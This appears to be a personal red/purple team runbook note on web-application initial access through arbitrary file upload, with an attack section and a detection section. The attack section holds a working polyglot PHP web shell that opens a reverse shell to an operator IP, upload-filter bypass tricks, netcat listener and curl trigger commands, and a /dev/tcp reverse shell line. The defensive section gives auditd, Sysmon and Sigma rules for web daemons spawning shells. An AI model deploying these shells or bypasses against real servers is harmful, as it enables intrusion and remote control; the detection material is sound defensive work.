---
title: "Initial FootHold & Web Shell Ingress"
aliases:
  - "Initial FootHold"
  - "RCE via File Upload"
  - "Web Application Ingress"
tags:
  - offensive-security/ingress
  - red-team/exploitation
  - blue-team/detection
  - purple-team/validation
  - mitre/t1190
  - mitre/t1505.003
  - web/rce
color: "#ff0055"
icon: "⚡"
flame: "burning-red-inferno"
date_created: 2026-09-24
last_modified: 2026-09-27
status: Tactical Operations Dossier
classification: RESTRICTED // RED_TEAM_LEAD // PURPLE_OPS
cvss_score: 9.8
summary: "Dual-lens weaponization and defense runbook for web application ingress, arbitrary file upload circumvention, web shell stagers, Sysmon webroot file creation, and Sigma webshell process heuristics."
---

<!-- BREADCRUMB TELEMETRY -->
<div style="font-family: var(--font-monospace); font-size: 11px; color: #4d6980; margin-bottom: 14px; letter-spacing: 0.5px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 245, 255, 0.15); padding-bottom: 6px;">
  <div>
    [[01 - Offensive Security|01 - Offensive Security]] / <span style="color: #ff0055; font-weight: bold;">Initial FootHold</span>
  </div>
  <div style="display: flex; gap: 10px; font-size: 10px;">
    <span style="color: #ff0055; font-weight: 700;">[RED_TEAM: ATTACK_OPS]</span>
    <span style="color: #00f0ff; font-weight: 700;">[BLUE_TEAM: TELEMETRY_DEFENSE]</span>
    <span style="color: #b026ff; font-weight: 700;">[PURPLE_TEAM: VALIDATION]</span>
  </div>
</div>

<!-- MISSION HUD HEADER -->
<div class="mission-header" style="border-top: 3px solid #ff0055; background: linear-gradient(180deg, rgba(255, 0, 85, 0.08) 0%, rgba(7, 11, 18, 0.95) 100%);">
  <div class="mission-top-strip">
    <span class="mission-id" style="color: #ff0055;">[OPERATIONAL_RUNBOOK // DUAL_LENS_SPEC v6.0]</span>
    <span class="mission-clearance" style="color: #00ff66; border-color: rgba(0, 255, 102, 0.4);">CLEARANCE: RED_TEAM_LEAD // PURPLE_ANALYST</span>
  </div>
  <h1 class="mission-title"><span class="accent-crimson" style="color: #ff0055;">INITIAL FOOTHOLD</span> // <span class="accent-cyan">WEB APPLICATION INGRESS</span></h1>
  <div style="color: #8faec5; font-size: 13px; line-height: 1.6;">
    Dual-lens technical blueprint detailing initial access exploitation against enterprise web applications. Offensive tradecraft focuses on bypassing MIME filters, file upload extension validation, and executing reflective web shell stagers. Defensive tradecraft implements Web Application Firewall (WAF) rule sets, webroot write audits, and process creation heuristics tracking anomalous children of web server daemons.
  </div>
  
  <div class="mission-metrics-row" style="margin-top: 14px;">
    <div class="mission-metric">ENTRY VECTOR: <strong style="color: #ff0055;">ARBITRARY FILE UPLOAD (RCE)</strong></div>
    <div class="mission-metric">CVSS SEVERITY: <strong style="color: #ff0055;">9.8 (CRITICAL)</strong></div>
    <div class="mission-metric">DEFENSE BARRIER: <strong style="color: #00f0ff;">WAF / SYSMON / EDR</strong></div>
  </div>
</div>

<!-- DUAL TELEMETRY SPLIT BADGE -->
<div style="display: grid; grid-template-columns: 1fr 1fr; gap: 14px; margin: 18px 0; font-family: var(--font-monospace);">
  <div style="background: rgba(255, 0, 85, 0.06); border: 1px solid rgba(255, 0, 85, 0.35); border-radius: 6px; padding: 12px 16px;">
    <div style="color: #ff0055; font-size: 11px; font-weight: 800; letter-spacing: 1px; margin-bottom: 4px;">🔴 SECTION 01 // RED TEAM OPERATIONS</div>
    <div style="font-size: 11px; color: #8faec5;">MIME header tampering, polyglot JPEG shells, double extension bypasses, and interactive reverse shell triggers.</div>
  </div>
  <div style="background: rgba(0, 245, 255, 0.06); border: 1px solid rgba(0, 245, 255, 0.35); border-radius: 6px; padding: 12px 16px;">
    <div style="color: #00f0ff; font-size: 11px; font-weight: 800; letter-spacing: 1px; margin-bottom: 4px;">🔵 SECTION 02 // BLUE &amp; PURPLE TEAM DEFENSE</div>
    <div style="font-size: 11px; color: #8faec5;">ModSecurity upload inspection, web daemon child process anomaly rules, Sysmon Event ID 11 forensics, and Sigma heuristics.</div>
  </div>
</div>

<!-- TACTICAL PIPELINE FLOW (ZERO MERMAID) -->
<div class="tactical-pipeline" style="margin: 20px 0;">
  <div class="pipeline-step step-complete">
    <div class="pipeline-step-badge">STAGE 01</div>
    <div class="pipeline-step-title">SURFACE RECON</div>
    <div class="pipeline-step-desc">[[01 - Offensive Security/Web FootPrinting|Web FootPrinting]] &amp; Auth</div>
  </div>
  <div class="pipeline-step step-complete">
    <div class="pipeline-step-badge">STAGE 02</div>
    <div class="pipeline-step-title">UPLOAD BYPASS</div>
    <div class="pipeline-step-desc">MIME Tamper &amp; Magic Bytes</div>
  </div>
  <div class="pipeline-step step-active">
    <div class="pipeline-step-badge">STAGE 03</div>
    <div class="pipeline-step-title">STAGER TRIGGER</div>
    <div class="pipeline-step-desc">HTTP GET / Upload Execution</div>
  </div>
  <div class="pipeline-step step-pending">
    <div class="pipeline-step-badge">STAGE 04</div>
    <div class="pipeline-step-title">TTY ELEVATION</div>
    <div class="pipeline-step-desc">Transition to [[01 - Offensive Security/Privilege Escalation|PrivEsc (UID 0)]]</div>
  </div>
</div>

---

# 🔴 SECTION 01 // RED TEAM OPERATIONS & EXPLOITATION

### Arbitrary File Upload Filter Evasion & Polyglot Payload Staging

Enterprise web applications and CMS administration portals frequently implement client-side or naive extension blacklists to prevent arbitrary code execution. Red team operators circumvent these restrictions by manipulating HTTP multipart headers, injecting magic bytes, and utilizing alternative execution extensions.

```
+───────────────────────────+   POST /upload.php   +────────────────────────────+
| Attacker Browser / Burp   | ───────────────────> | Application Server Filter  |
| Content-Type: image/jpeg  |                      | Checks Content-Type Header |
+───────────────────────────+                      +────────────────────────────+
              │                                                │
              │ Injects Magic Bytes (\xFF\xD8\xFF\xE0)         v
              └──────────────────────────────────> | Validates as Image         |
                                                   | Writes payload.phtml       |
                                                   | to /content/uploads/       |
                                                   +────────────────────────────+
```

#### Evasion Tradecraft Techniques:
1. **MIME-Type Spoofing:** Replacing `Content-Type: application/x-php` with `Content-Type: image/jpeg` or `image/png`.
2. **Alternative Executable Extensions:** Testing unblocked execution handlers (`.phtml`, `.php5`, `.phar`, `.inc`, `.config`).
3. **Magic Byte Prepending:** Prepending valid image headers (e.g., `GIF89a;` or JPEG magic bytes `\xFF\xD8\xFF\xE0`) so backend file sanitizers identify the file as an image.

> [!code-red] OPERATOR_PAYLOAD // POLYGLOT PHP REVERSE SHELL STAGER
> ```php
> GIF89a;
> <?php
> // Reflective command execution cradle
> if (isset($_REQUEST['cmd'])) {
>     $cmd = ($_REQUEST['cmd']);
>     echo "<pre>" . shell_exec($cmd) . "</pre>";
> }
> 
> // Background TCP reverse connection
> if (isset($_REQUEST['rev'])) {
>     $sock = fsockopen("10.10.14.88", 4444);
>     $proc = proc_open("/bin/sh -i", array(0=>$sock, 1=>$sock, 2=>$sock), $pipes);
> }
> ?>
> ```

---

### Ingress Trigger & Interactive Reverse Shell Spawn

Once the stager is written to the remote filesystem (e.g., `http://10.129.42.190/nibbleblog/content/private/plugins/my_image/image.php`), trigger the payload via HTTP GET while maintaining an active listener.

> [!code-red] OPERATOR_STAGER // NETCAT LISTENER & TTY STABILIZATION CRADLE
> ```bash
> # 1. Launch listener on attacker infrastructure
> nc -lvnp 4444
> 
> # 2. Trigger web shell execution via curl
> curl -s -k "http://10.129.42.190/nibbleblog/content/private/plugins/my_image/image.php?rev=1"
> 
> # 3. Immediately stabilize raw terminal session
> python3 -c 'import pty; pty.spawn("/bin/bash")'
> # Press Ctrl+Z to background shell
> stty raw -echo; fg
> export TERM=xterm-256color
> reset
> ```

---

# 🔵 SECTION 02 // BLUE & PURPLE TEAM DEFENSE

### Web Daemon Process Tree Anomaly Detection

In a hardened enterprise architecture, web server daemons (`apache2`, `nginx`, `httpd`, `w3wp.exe`) should **never** directly spawn interactive command interpreters (`bash`, `sh`, `cmd.exe`, `powershell.exe`). Spawning a command interpreter as a direct child of a web service is an immediate indicator of remote code execution (RCE).

```
[ALERT: CRITICAL] Web Daemon Abnormal Child Process Detected
PARENT PROCESS: /usr/sbin/apache2 (PID 1420, UID 33: www-data)
      └── CHILD PROCESS: /bin/sh -i (PID 3892, EUID 33)
            └── NETWORK SOCKET: ESTABLISHED -> 10.10.14.88:4444
```

> [!code-blue] SOC_TELEMETRY // LINUX AUDITD WEB PROCESS INGRESS RULE
> ```bash
> # Capture any execution spawned under the www-data UID context (typically UID 33)
> -a always,exit -F arch=b64 -S execve -F uid=33 -k web_daemon_execution
> -a always,exit -F arch=b32 -S execve -F uid=33 -k web_daemon_execution
> 
> # Monitor unauthorized write activity to webroot document paths
> -w /var/www/html/ -p wa -k webroot_file_tampering
> ```

---

### Windows Sysmon FileCreate & Process Creation Forensics

On Windows IIS environments, monitor **Sysmon Event ID 11 (FileCreate)** for unexpected scripting extensions appearing in webroot directories, and **Sysmon Event ID 1 (ProcessCreate)** for `w3wp.exe` launching shell binaries:

> [!code-blue] SOC_TELEMETRY // SYSMON WEBSHELL DETECTION FILTER (SysmonConfig.xml)
> ```xml
> <Sysmon schemaversion="4.90">
>   <EventFiltering>
>     <RuleGroup name="Web Shell Detection" groupRelation="or">
>       <!-- Sysmon Event ID 11: File Creation in Web Directories -->
>       <FileCreate onmatch="include">
>         <TargetFilename condition="contains">\inetpub\wwwroot\</TargetFilename>
>         <TargetFilename condition="end with">.aspx</TargetFilename>
>         <TargetFilename condition="end with">.ashx</TargetFilename>
>         <TargetFilename condition="end with">.asp</TargetFilename>
>       </FileCreate>
>       <!-- Sysmon Event ID 1: Process Creation by IIS Worker -->
>       <ProcessCreate onmatch="include">
>         <ParentImage condition="end with">w3wp.exe</ParentImage>
>         <Image condition="end with">cmd.exe</Image>
>         <Image condition="end with">powershell.exe</Image>
>         <Image condition="end with">whoami.exe</Image>
>       </ProcessCreate>
>     </RuleGroup>
>   </EventFiltering>
> </Sysmon>
> ```

---

### Production Sigma Detection Rule: Web Server Spawning Command Shell

Deploy this rule to intercept initial footholds across enterprise monitoring points:

> [!code-blue] SIGMA_RULE // SUSPICIOUS PROCESS SPAWNED BY WEB SERVER DAEMON
> ```yaml
> title: Web Server Spawning Interactive Command Shell
> id: 3a28c2e9-74d1-4a11-b0e6-98124b823e21
> status: production
> description: Detects shell execution directly spawned by web server daemons, indicating web shell exploitation
> references:
>     - https://attack.mitre.org/techniques/T1505/003/
>     - https://attack.mitre.org/techniques/T1190/
> author: GHOST_NET Cyber Defense Core
> date: 2026-09-27
> logsource:
>     category: process_creation
>     product: linux
> detection:
>     web_daemons:
>         ParentImage|endswith:
>             - '/apache2'
>             - '/httpd'
>             - '/nginx'
>             - '/php-fpm'
>     shells:
>         Image|endswith:
>             - '/sh'
>             - '/bash'
>             - '/dash'
>             - '/python'
>             - '/python3'
>     condition: web_daemons and shells
> fields:
>     - Image
>     - CommandLine
>     - ParentImage
>     - User
> level: critical
> ```

---

### Atomic Red Team Purple Emulation Runbook

| Emulation ID | MITRE Technique | Emulation Command (Attack Vector) | Expected Defense Signature |
| :--- | :--- | :--- | :--- |
| **ART-1190-01** | `T1190: Exploit Web App` | `curl -F "file=@shell.phtml" http://target/upload.php` | WAF Rule 932130 (Upload block) |
| **ART-1505-01** | `T1505.003: Web Shell` | `curl http://target/uploads/shell.phtml?cmd=id` | Sysmon Event ID 1 (`w3wp` / `apache2`) |
| **ART-1059-04** | `T1059.004: Unix Shell` | `/bin/bash -i >& /dev/tcp/10.10.14.88/4444 0>&1` | Auditd `web_daemon_execution` |

---

## 🔗 Neural Synapse Connections
* **Operations Board:** [[01 - Offensive Security/Red Team Operations Board|Kill Chain Phase 02: Initial Access & Weaponization]]
* **Upstream Surface Discovery:** [[01 - Offensive Security/Web FootPrinting|Web FootPrinting]] | [[01 - Offensive Security/Enumeration|Enumeration]]
* **Downstream TTY Spawns:** [[01 - Offensive Security/Types Of Shells|Types Of Shells]]
* **Payload Ingestion:** [[01 - Offensive Security/File Transfer|File Transfer & Egress Protocols]]
* **Administrative Elevation:** [[01 - Offensive Security/Privilege Escalation|Privilege Escalation (UID 0)]]
* **Incident Forensics:** [[00 - Incident Response/Nexus Incident|Nexus Incident Triage]]